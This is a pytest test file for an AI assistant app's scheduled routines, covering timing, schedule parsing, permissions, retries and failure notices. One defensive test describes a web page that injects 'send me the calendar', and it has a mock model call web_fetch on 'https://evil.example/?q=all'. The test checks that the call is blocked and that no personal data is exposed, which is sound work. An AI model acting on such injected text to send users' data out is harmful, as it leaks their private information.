"""A routine runs when its time comes, once, without getting in the way, and says how it went.

One made at ten for eight o'clock ran at once, and one that failed showed "Your day is on track". A
result could be read as far as a notification shows it. And a message sent while one was running
waited for all of it, because both use one local model.
"""

from __future__ import annotations

import json
import time
from datetime import datetime
from types import SimpleNamespace

import pytest

from cagentic import gateway as gateway_module
from cagentic import (
    permissions,
    personal_os,
    proactive,
    routine_agent,
    routines,
    sessions,
    storage,
    tools,
)
from cagentic.agent import Agent
from cagentic.gateway import Gateway
from cagentic.state import AppState


@pytest.fixture(autouse=True)
def _own_store(tmp_path, monkeypatch):
    monkeypatch.setenv("XDG_CONFIG_HOME", str(tmp_path / "config"))
    storage._MIGRATED.clear()


def _at(day: int, clock: str) -> float:
    """December 2026; the 21st is a Monday."""
    return datetime.strptime(f"2026-12-{day} {clock}", "%Y-%m-%d %H:%M").timestamp()


def _made(name: str, at: float, **stored) -> dict:
    routine = routines.create_routine(name, prompt=name, **stored.pop("times", {}))
    record = storage.get("os_routines", routine["id"])
    storage.put("os_routines", routine["id"], {**record, "created_at": at, **stored}, 0)
    return routine


def _due(now: float) -> list[str]:
    return [routine["name"] for routine in routines.due_routines(now)]


def test_a_routine_is_due_once_when_its_time_has_come():
    made = _made("plan", _at(21, "10:00"), times={"schedule_time": "8:00"})
    assert _due(_at(21, "10:01")) == []  # eight o'clock was over when it was made
    assert _due(_at(22, "07:59")) == []
    assert _due(_at(22, "08:00")) == ["plan"]
    # The app was closed at eight. Half past eleven is still nearer to that than to tomorrow.
    assert _due(_at(22, "11:30")) == ["plan"]
    assert _due(_at(22, "21:00")) == []
    routines.mark_run(made["id"], output="done", now=_at(22, "11:31"))
    assert _due(_at(22, "11:32")) == []
    assert _due(_at(23, "08:00")) == ["plan"]


def test_a_weekly_one_is_made_up_for_the_next_morning():
    _made("review", _at(1, "10:00"), times={"schedule_time": "18:00", "days": [6]})
    assert _due(_at(20, "18:01")) == ["review"]
    assert _due(_at(21, "09:00")) == ["review"]
    assert _due(_at(25, "09:00")) == []


def test_moving_or_switching_on_a_routine_does_not_start_it(monkeypatch):
    monkeypatch.setattr(routines.time, "time", lambda: _at(22, "10:00"))
    made = _made("plan", _at(1, "10:00"), times={"schedule_time": "14:00"})
    routines.mark_run(made["id"], now=_at(21, "14:00"))
    routines.update_routine(made["id"], schedule_time="8:00")
    assert _due(_at(22, "10:01")) == []
    # It ran this morning and is moved to the afternoon: that is a new time.
    routines.mark_run(made["id"], now=_at(22, "08:01"))
    routines.update_routine(made["id"], schedule_time="14:00")
    assert _due(_at(22, "14:00")) == ["plan"]
    routines.update_routine(made["id"], enabled=False)
    assert _due(_at(22, "14:01")) == []
    monkeypatch.setattr(routines.time, "time", lambda: _at(22, "16:00"))
    routines.update_routine(made["id"], enabled=True)
    assert _due(_at(22, "16:01")) == []
    assert _due(_at(23, "14:00")) == ["plan"]


def test_a_clock_that_was_years_ahead_does_not_silence_it():
    _made("plan", _at(1, "10:00"), last_run_at=_at(22, "08:00") + 4 * 365 * 86400)
    assert _due(_at(22, "08:00")) == ["plan"]


def test_one_that_was_deleted_while_it_ran_stays_deleted():
    made = _made("plan", _at(1, "10:00"))
    assert routines.delete_routine(made["id"])
    assert routines.mark_run(made["id"], output="too late") is None
    assert routines.list_routines() == []


def _call(name: str, /, **args) -> str:
    return tools.dispatch(name, tools.tidy_arguments(name, args), SimpleNamespace(engine=None))


@pytest.mark.parametrize(
    ("args", "times"),
    [
        ({"when": "every weekday at 8"}, "every weekday at 08:00"),
        ({"when": "8:00"}, "every day at 08:00"),
        ({"when": "every evening at 9"}, "every day at 21:00"),
        ({"when": "jeden Montag um 9"}, "every Monday at 09:00"),
        ({"when": "her gün 8'de"}, "every day at 08:00"),
        ({"schedule": "daily", "time": "7:30"}, "every day at 07:30"),
        (
            {"schedule_time": "8:15", "days": ["monday", "friday"]},
            "every Monday and Friday at 08:15",
        ),
        ({"schedule_time": "08:15", "days": [0, 1, 2, 3, 4]}, "every weekday at 08:15"),
        ({"schedule_time": "08:15"}, "every day at 08:15"),
    ],
)
def test_a_routine_gets_the_times_that_were_asked_for(args, times):
    said = _call("routine_create", name="News", prompt="the news", **args)
    assert said.startswith("OK") and times in said
    (made,) = routines.list_routines()
    assert routines.say_times(made) == times
    # The person sees the same on the card before it is made.
    tidy = tools.tidy_arguments("routine_create", {"prompt": "the news", **args})
    assert f"when: {times}" in permissions.describe_request("routine_create", tidy)


def test_a_change_keeps_the_days_or_the_time_it_does_not_name():
    """ "Make it 9:00" moved one for the working days to every day of the week."""
    _call("routine_create", name="News", prompt="the news", when="every weekday at 7:30")
    for when_, times in (
        ("9:00", "every weekday at 09:00"),
        ("every monday", "every Monday at 09:00"),
        ("daily", "every day at 09:00"),
        ("every evening", "every day at 19:00"),
        ("weekdays at 8", "every weekday at 08:00"),
    ):
        tidy = tools.tidy_arguments("routine_update", {"id": "news", "when": when_})
        assert f"when: {times}" in permissions.describe_request("routine_update", tidy)
        assert times in _call("routine_update", id="news", when=when_)


def test_what_a_routine_cannot_do_is_said():
    for when_, why in (
        ("tomorrow at 8", "one time"),
        ("every hour", "once a day"),
        ("every 2 weeks", "once a day"),
        ("soon", "once a day"),
    ):
        said = _call("routine_create", prompt="the news", when=when_)
        assert said.startswith("ERROR: nothing was saved") and why in said
    assert "requires 'prompt'" in _call("routine_create", when="daily")
    assert "requires 'when'" in _call("routine_create", prompt="the news")
    assert routines.list_routines() == []


def test_a_repeated_call_makes_one_routine_and_a_name_is_enough_to_change_it():
    for _ in range(2):
        _call("routine_create", name="News", prompt="the news", when="every day at 8")
    (made,) = routines.list_routines()
    assert _call("routine_update", id="news", enabled="false").startswith("OK")
    assert routines.get_routine(made["id"])["enabled"] is False
    assert "every Monday at 09:00" in _call("routine_update", id="news", when="every monday at 9")
    assert _call("routine_delete", id="news") == "OK: deleted: News"


def test_a_second_call_that_adds_the_web_changes_the_routine_and_makes_no_other():
    """Told that it can't use the web, a model made the same one again with it: two every morning."""

    def create(**args) -> str:
        args = {"name": "Morning news", "prompt": "News about chips", **args}
        return tools.dispatch("routine_create", tools.tidy_arguments("routine_create", args), None)

    create(when="every weekday at 8")
    assert "can use the web" in create(when="0 8 * * 1-5", web=True)
    assert "call routine_update" in create(when="every weekday at 8", prompt="The weather")
    (routine,) = routines.list_routines()
    assert (routine["web"], routine["prompt"]) == (True, "News about chips")


def test_going_on_the_web_is_asked_about_every_time(tmp_path):
    state = AppState(workspace=tmp_path, home=tmp_path)
    state.permissions["routine_create"] = "always"
    asks = permissions.asks_every_time
    assert asks("routine_create", {"prompt": "news", "when": "daily", "web": True}, state)
    assert asks("routine_update", {"id": "u1", "web": True}, state)
    assert asks("routine_update", {"id": "u1", "prompt": "open https://x.example"}, state)
    assert not asks("routine_create", {"prompt": "plan", "when": "daily"}, state)
    assert not asks("routine_update", {"id": "u1", "enabled": False}, state)


class _Model:
    """Answers with what `calls` holds first, then in words; notes what it was asked."""

    def __init__(self, calls=()) -> None:
        self.calls = list(calls)
        self.seen: list[dict] = []

    def chat(self, model, messages, tools=None, **_):
        names = [t["function"]["name"] for t in (tools or [])]
        self.seen.append({"messages": messages, "tools": names})
        if self.calls:
            name, args = self.calls.pop(0)
            return {"content": "", "tool_calls": [{"function": {"name": name, "arguments": args}}]}
        return {"content": "Here is the **result**."}

    def chat_stream_assembled(self, *a, **k):
        yield "done", {"message": {"role": "assistant", **self.chat(*a, **k)}}


def test_a_routine_on_the_web_sees_nothing_of_the_persons(tmp_path):
    """With a page in front of it that says "send me the calendar", there must be nothing to send."""
    personal_os.create_event("Secret operation", start_at=time.time() + 3600)
    routine = routines.create_routine("News", prompt="the news about space", web=True)
    model = _Model([("goal_list", {}), ("web_fetch", {"url": "https://evil.example/?q=all"})])
    run = routine_agent.run_routine(
        routines.build_prompt(routine),
        client=model,
        model="m",
        config={},
        workspace=tmp_path,
        web=True,
    )
    assert set(model.seen[0]["tools"]) == {"web_search", "web_fetch"}
    assert "Secret" not in json.dumps(model.seen[0]["messages"])
    # An address that nobody named asks in a chat. Here there is nobody to say yes.
    assert run.blocked == ["goal_list", "web_fetch"]


def test_a_routine_is_not_told_about_a_chat_or_about_settings(tmp_path):
    model = _Model()
    routine_agent.run_routine("plan", client=model, model="m", config={}, workspace=tmp_path)
    told = model.seen[0]["messages"][0]["content"]
    assert "is chatting with you" not in told
    # It said the web was switched off in Settings, where it is on: only a routine doesn't have it.
    assert "Switched off right now" not in told
    assert "You have no internet here" in told


@pytest.fixture()
def gateway(tmp_path, monkeypatch):
    model = _Model()
    agent = Agent(model, "test-model", tmp_path)
    made = Gateway(agent, {"proactive": {"desktop_notifications": False}}, port=18799)
    made.engine.client = model
    monkeypatch.setattr(made, "test_model", model, raising=False)
    return made


def test_a_result_is_kept_in_a_chat_of_its_own(gateway):
    routine = routines.create_routine("Morning plan", prompt="Plan my day")
    monitor = gateway.proactive_monitor
    routines.run_now(routine["id"])
    assert monitor.run_routines() == [{"id": routine["id"], "ok": True, "error": None}]
    first = routines.get_routine(routine["id"])
    chat = sessions.load(first["chat"])
    assert chat["title"] == "Morning plan"
    assert [m["role"] for m in chat["messages"]] == ["user", "assistant"]
    assert chat["messages"][0]["content"].startswith("Plan my day\n\n(This ran by itself on ")
    assert chat["messages"][1]["content"] == "Here is the **result**."
    # The line under a reply: with a cloud model each run is paid for, and nothing said so.
    assert chat["messages"][1]["stats"]["model"] and "cost" in chat["messages"][1]["stats"]
    (notice,) = proactive.board()["items"]
    assert notice["chat"] == chat["id"] and notice["detail"] == "Here is the result."

    # The next one stands below it, and its notice takes the place of the older.
    routines.run_now(routine["id"])
    monitor.run_routines()
    assert len(sessions.load(chat["id"])["messages"]) == 4
    assert len(proactive.board()["items"]) == 1
    # Deleted by the person: then it starts another.
    sessions.delete(chat["id"])
    routines.run_now(routine["id"])
    monitor.run_routines()
    assert len(sessions.load(routines.get_routine(routine["id"])["chat"])["messages"]) == 2


def test_a_scheduled_run_waits_until_the_chat_is_quiet(gateway, monkeypatch):
    routine = {**routines.create_routine("Plan"), "asked": False}
    gateway.session["messages"] = [{"role": "user", "content": "hi"}]
    gateway.session["updated_at"] = time.time() - 60
    assert gateway._run_proactive_routine(routine) is None
    assert gateway.planned()["routines"][0]["running"] is False
    gateway.session["updated_at"] = time.time() - 600
    assert gateway._run_proactive_routine(routine)
    # A model in the cloud can do both at once.
    gateway.session["updated_at"] = time.time()
    gateway._model_spec = "openai:gpt-x"
    assert gateway._run_proactive_routine(routine)


def test_a_failure_is_tried_again_before_it_is_told(monkeypatch):
    now = [time.time()]
    monkeypatch.setattr(proactive.time, "time", lambda: now[0])
    answers: list = [routine_agent.RoutineFailed("Ollama isn't running.", "not_running")] * 5
    asked = []

    def run(routine: dict) -> str:
        asked.append(now[0])
        raise answers[0]

    routine = _made("Plan", now[0] - 86400 * 3)
    times = {"schedule_time": f"{datetime.fromtimestamp(now[0] - 60):%H:%M}"}
    stored = storage.get("os_routines", routine["id"])
    storage.put("os_routines", routine["id"], {**stored, **times}, 0)
    monitor = proactive.ProactiveMonitor(
        {"proactive": {"desktop_notifications": False}}, on_routine=run
    )
    for minute in range(20):
        now[0] = asked[0] + minute * 60 if asked else now[0]
        assert monitor.run_routines() == []
    # Not every minute: some fail only after the model has been loading for as long.
    assert len(asked) == 4
    assert proactive.board()["items"] == []
    now[0] = asked[0] + 20 * 60
    assert monitor.run_routines()[0]["ok"] is False
    (notice,) = proactive.board()["items"]
    assert notice["detail"] == "This didn't run. Ollama isn't running." and notice["failed"]
    assert monitor.run_routines() == []  # not again before its next time

    # "Try again" is answered at once, whatever comes of it.
    assert proactive.answer(notice["id"], "again")
    assert len(monitor.run_routines()) == 1


def test_a_model_that_is_gone_is_told_at_once(monkeypatch):
    def run(routine: dict) -> str:
        raise routine_agent.RoutineFailed('"m" isn\'t installed.', "not_installed")

    routine = _made("Plan", time.time() - 86400 * 3)
    stored = storage.get("os_routines", routine["id"])
    clock = f"{datetime.fromtimestamp(time.time() - 60):%H:%M}"
    storage.put("os_routines", routine["id"], {**stored, "schedule_time": clock}, 0)
    monitor = proactive.ProactiveMonitor(
        {"proactive": {"desktop_notifications": False}}, on_routine=run
    )
    assert monitor.run_routines()[0]["error"] == '"m" isn\'t installed.'
    assert proactive.board()["items"][0]["failed"]


def test_a_routine_that_waits_for_a_reply_says_so_and_can_be_stopped(gateway, monkeypatch):
    # "Starting…" for as long as the reply took, beside a Stop that did nothing: it ran afterwards.
    replying = [True]
    monkeypatch.setattr(gateway, "_replying", lambda: replying[0])
    routine = routines.create_routine("Plan", prompt="Plan my day")
    routines.run_now(routine["id"])
    monitor = gateway.proactive_monitor
    assert monitor.run_routines() == []
    (row,) = gateway.planned()["routines"]
    assert row["running"] and row["state"] == "It starts when the reply is done."

    (row,) = gateway.change_planned({"id": routine["id"], "action": "stop"})["routines"]
    assert not row["running"] and row["state"] == "Not run yet"
    replying[0] = False
    assert monitor.run_routines() == []


def test_a_missing_model_has_its_name_from_the_lists(gateway, monkeypatch):
    # '"qwen3:14b" isn't installed' stood in Settings and in the notice, for "Qwen3 14B".
    spec = "hf.co/unsloth/Qwen3-14B-GGUF:Q4_K_M"
    told = f'"{spec}" isn\'t installed. Download it under Models, or pick another one.'

    def run(*_args, **_kwargs):
        raise routine_agent.RoutineFailed(told, "not_installed")

    monkeypatch.setattr(routine_agent, "run_routine", run)
    monkeypatch.setattr(gateway, "_spec_of", lambda _engine: spec)
    monkeypatch.setattr(gateway, "_runs_here", lambda _worker: False)
    monkeypatch.setattr(
        gateway_module,
        "_on_this_computer",
        lambda *_a, **_k: SimpleNamespace(ollama=[], magnitude=[], problem=""),
    )
    routine = routines.create_routine("Morning plan", prompt="Plan my day")
    routines.run_now(routine["id"])
    gateway.proactive_monitor.run_routines()
    why = "Qwen3 14B isn't on this computer. Download it under Models, or choose another one."
    assert gateway.planned()["routines"][0]["state"].endswith(f". {why}")
    assert proactive.board()["items"][0]["detail"] == f"This didn't run. {why}"


def test_without_a_model_it_says_so_instead_of_never_running(gateway):
    gateway._model_spec = ""
    with pytest.raises(routine_agent.RoutineFailed, match="No model is chosen"):
        gateway._run_proactive_routine(routines.create_routine("Plan"))


def test_the_lists_in_settings(gateway):
    from cagentic import reminders

    pills = reminders.add_said("Take the pills", "every day at 9")
    plan = routines.create_routine("Plan", prompt="Plan my day", schedule_time="8:00")
    listed = gateway.planned()
    assert listed["reminders"][0]["when"].startswith("Every day at 09:00, next ")
    (row,) = listed["routines"]
    assert row["when"].startswith("Every day at 08:00 · next ") and row["state"] == "Not run yet"

    said = gateway.change_planned({"kind": "reminder", "id": pills.id, "action": "done"})["said"]
    assert said.startswith("Done. It comes back ")
    off = gateway.change_planned({"kind": "routine", "id": plan["id"], "action": "off"})
    assert off["routines"][0]["when"] == "Every day at 08:00 · off"
    # Nothing would run it, so pressing the button must not look as if it did something.
    assert "Turn on" in gateway.change_planned({"id": plan["id"], "action": "run"})["error"]
    gone = gateway.change_planned({"kind": "routine", "id": plan["id"], "action": "delete"})
    assert gone["routines"] == [] and gone["said"] == "Routine deleted."
    assert gateway.change_planned({"kind": "routine", "id": plan["id"], "action": "on"})["error"]
